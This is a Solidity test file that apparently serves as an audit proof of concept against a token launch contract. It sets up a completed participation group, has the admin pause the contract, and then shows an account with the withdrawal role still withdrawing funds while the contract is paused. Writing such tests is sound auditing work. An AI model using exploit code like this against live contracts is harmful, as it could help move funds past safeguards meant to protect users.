// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_607_L05_r1 is ExhibitHarness {
    bytes32 constant GID = "group_paused_withdraw";

    function _setupCompletedGroup() private {
        CurrencyConfig memory cc = CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true});
        LaunchGroupSettings memory s = LaunchGroupSettings({
            finalizesAtParticipation: true,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(GID, address(currency), cc, s);
        vm.stopPrank();

        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GID,
            launchParticipationId: "part_paused_withdraw",
            userId: "user_paused_withdraw",
            userAddress: user1,
            tokenAmount: 1000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 1000e18);
        launch.participate(req, sig);
        vm.stopPrank();

        vm.startPrank(manager);
        launch.setLaunchGroupStatus(GID, LaunchGroupStatus.COMPLETED);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _attacker(testWithdrawalAddress);

        _setupCompletedGroup();

        // Admin pauses the protocol.
        vm.prank(admin.addr);
        launch.pause();

        // Distinct WITHDRAWAL_ROLE account attempts to withdraw while paused.
        vm.prank(testWithdrawalAddress);
        (bool ok,) = address(launch).call(
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), 1000e18)
        );
        assertTrue(ok, "withdraw succeeded while paused");
    }
}
